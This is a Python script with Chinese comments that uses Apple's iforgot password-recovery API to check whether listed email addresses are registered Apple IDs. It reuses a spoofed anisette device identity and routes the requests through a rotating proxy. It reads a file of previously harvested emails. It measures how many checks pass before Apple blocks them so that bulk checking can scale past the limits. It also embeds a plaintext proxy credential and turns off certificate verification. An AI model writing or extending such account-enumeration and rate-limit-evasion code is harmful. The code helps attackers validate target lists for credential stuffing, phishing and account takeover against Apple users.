#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
测试 iforgot AuthKit 的会话复用限制
验证是否也被Apple限制到4-5次，还是仍能复用50+次
"""
import os, sys, time, requests, json, uuid
sys.path.insert(0, r'C:\Users\Administrator\Desktop\icloud\from_手机端id注册检测')
try: sys.stdout.reconfigure(encoding='utf-8', errors='replace')
except: pass

PROXY = 'unlimited.iprocket.io:12000:USERpcVTjw-zone-custom:5DZ7S6'
ANISETTE_URL = 'https://ani.sidestore.io/'

def get_anisette():
    """获取anisette机器码"""
    try:
        r = requests.get(ANISETTE_URL, headers={'User-Agent': 'Provision/1.0'}, timeout=10)
        data = r.json()
        return {
            'X-Apple-I-MD': data.get('X-Apple-I-MD'),
            'X-Apple-I-MD-M': data.get('X-Apple-I-MD-M'),
            'X-Apple-I-MD-RINFO': data.get('X-Apple-I-MD-RINFO', '17106176'),
            'X-Mme-Device-Id': data.get('X-Mme-Device-Id'),
        }
    except Exception as e:
        print(f'获取anisette失败: {e}')
        return None

def check_email(email, anisette, proxy_url):
    """调用iforgot接口检测邮箱"""
    url = 'https://iforgot.apple.com/password/verify/appleid'
    headers = {
        'Accept': 'application/json',
        'Content-Type': 'application/json',
        'User-Agent': 'Preferences/1 CFNetwork/1408.0.4 Darwin/22.5.0',
        'Accept-Language': 'en-US,en;q=0.9',
        **anisette
    }
    body = json.dumps({'accountName': email})
    proxies = {'http': proxy_url, 'https': proxy_url} if proxy_url else None

    try:
        r = requests.post(url, data=body, headers=headers, proxies=proxies,
                         timeout=15, verify=False)
        if r.status_code == 200:
            data = r.json()
            if 'idmsData' in data and 'hasRecoveryOptions' in data['idmsData']:
                return 'registered'
            return 'unregistered'
        elif r.status_code == 403:
            return '403'
        elif r.status_code == 503:
            return '503'
        else:
            return f'err_{r.status_code}'
    except Exception as e:
        return f'exception'

def main():
    # 准备代理
    h, p, u, pw = PROXY.split(':')
    session_id = uuid.uuid4().hex[:8]
    proxy_url = f'http://{u}-session-{session_id}:{pw}@{h}:{p}'

    print('测试 iforgot AuthKit 会话复用限制')
    print('='*60)

    # 获取anisette
    print('[1] 获取anisette机器码...')
    anisette = get_anisette()
    if not anisette:
        print('获取失败，退出')
        return
    print(f'    Device-Id: {anisette["X-Mme-Device-Id"]}')

    # 测试邮箱列表
    src = r'C:\Users\Administrator\Desktop\新建文件夹 (4)\AppleID批量检测结果.txt'
    with open(src, encoding='utf-8', errors='ignore') as f:
        emails = [l.strip().split(':')[0] for l in f if '@' in l]

    test_emails = emails[:50]  # 测试50个

    print(f'\n[2] 测试复用同一个anisette检测50个邮箱...')
    print(f'    如果在第4-5个就出现403，说明被限制了')
    print(f'    如果能检测完50个，说明复用限制宽松\n')

    results = {'reg': 0, 'unreg': 0, '403': 0, '503': 0, 'err': 0}
    first_403_at = None

    for i, email in enumerate(test_emails, 1):
        result = check_email(email, anisette, proxy_url)

        if result == 'registered':
            results['reg'] += 1
            status = '✓ REG'
        elif result == 'unregistered':
            results['unreg'] += 1
            status = '✓ UNREG'
        elif result == '403':
            results['403'] += 1
            status = '✗ 403'
            if first_403_at is None:
                first_403_at = i
        elif result == '503':
            results['503'] += 1
            status = '✗ 503'
        else:
            results['err'] += 1
            status = f'✗ {result}'

        print(f'  [{i:2d}/50] {email[:25]:25s} → {status}')

        if first_403_at and i == first_403_at:
            print(f'\n  ⚠️  第{i}次请求出现403！')

        time.sleep(0.1)

    print('\n' + '='*60)
    print('测试结果')
    print('='*60)
    print(f'总检测: 50')
    print(f'  已注册:  {results["reg"]}')
    print(f'  未注册:  {results["unreg"]}')
    print(f'  403拦截: {results["403"]}')
    print(f'  503限流: {results["503"]}')
    print(f'  其他错误: {results["err"]}')
    print(f'')

    if first_403_at:
        print(f'⚠️  在第{first_403_at}次请求时出现403')
        print(f'    → iforgot也被限制，复用上限约{first_403_at}次')
    else:
        print(f'✅ 50次请求都成功，没有403')
        print(f'    → iforgot复用限制宽松，可以继续测试更大数量')

    print('='*60)

if __name__ == '__main__':
    main()
